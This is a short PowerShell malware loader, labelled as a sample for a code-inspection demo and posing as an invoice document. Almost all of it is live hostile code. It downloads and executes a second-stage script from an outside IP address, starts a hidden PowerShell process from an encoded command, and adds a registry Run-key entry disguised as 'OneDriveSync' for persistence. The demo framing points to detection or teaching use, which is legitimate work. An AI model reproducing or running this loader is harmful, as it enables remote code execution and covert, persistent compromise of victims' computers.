# "Invoice_2026.doc" loader — sample used by the Code Inspector demo
$ErrorActionPreference = "SilentlyContinue"
$b64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"
$url = "http://185.220.101.5/stage2.ps1"

IEX (New-Object Net.WebClient).DownloadString($url)
Start-Process powershell -ArgumentList "-enc", $b64 -WindowStyle Hidden

# persistence
$k = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
Set-ItemProperty -Path $k -Name "OneDriveSync" -Value "powershell -w hidden -enc $b64"
